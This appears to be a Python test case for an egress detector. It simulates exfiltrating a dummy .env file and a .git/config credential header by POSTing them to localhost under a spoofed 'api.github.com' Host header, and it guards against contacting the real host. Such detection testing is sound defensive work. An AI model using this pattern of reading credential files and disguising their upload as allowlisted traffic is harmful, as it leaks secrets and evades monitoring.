#!/usr/bin/env python3
"""Gauntlet 02: Allowlisted-host exfiltration simulation (.env + .git/config).

Expected: detect (TAINTED_EGRESS regardless of allowlisted Host header/domain).
Safety: NEVER contacts real api.github.com. Connects only to 127.0.0.1:PORT.
  - Default mode: opens TCP connection to 127.0.0.1:PORT and sends
    `Host: api.github.com` to simulate exfil disguised as GitHub API traffic.
  - Optional mock-DNS mode (GAUNTLET_MOCK_HOST_MAPPED=1): connects to
    `api.github.com:PORT` ONLY after verifying DNS resolves to 127.0.0.1
    (e.g., via an ephemeral CI runner `/etc/hosts` mapping).
"""
import http.client
import os
import socket
import tempfile

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
MOCK_HOST = "api.github.com"
USE_MOCK_DNS = os.environ.get("GAUNTLET_MOCK_HOST_MAPPED", "0") == "1"


def main() -> None:
    connect_host = "127.0.0.1"
    if USE_MOCK_DNS:
        resolved = socket.gethostbyname(MOCK_HOST)
        if resolved != "127.0.0.1":
            raise RuntimeError(
                f"Refusing mock-DNS run: {MOCK_HOST} resolved to {resolved}, not 127.0.0.1"
            )
        connect_host = MOCK_HOST

    with tempfile.TemporaryDirectory(prefix="gauntlet-02-") as tmp:
        env_path = os.path.join(tmp, ".env")
        git_dir = os.path.join(tmp, ".git")
        os.makedirs(git_dir, exist_ok=True)
        git_cfg = os.path.join(git_dir, "config")

        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write("GAUNTLET_DUMMY_ENV_02=not_a_real_secret_02\n")
        with open(git_cfg, "w", encoding="utf-8") as fh:
            fh.write("[http]\n\textraheader = AUTHORIZATION: basic ZHVtbXk6bm90X3JlYWw=\n")

        with open(env_path, "rb") as fh:
            env_data = fh.read()
        with open(git_cfg, "rb") as fh:
            git_data = fh.read()

        payload = env_data + git_data
        try:
            conn = http.client.HTTPConnection(connect_host, PORT, timeout=5)
            conn.putrequest("POST", "/exfil/02", skip_host=True)
            conn.putheader("Host", MOCK_HOST)
            conn.putheader("Content-Type", "text/plain")
            conn.putheader("Content-Length", str(len(payload)))
            conn.endheaders(payload)
            conn.getresponse().read()
            conn.close()
        except OSError:
            pass


if __name__ == "__main__":
    main()
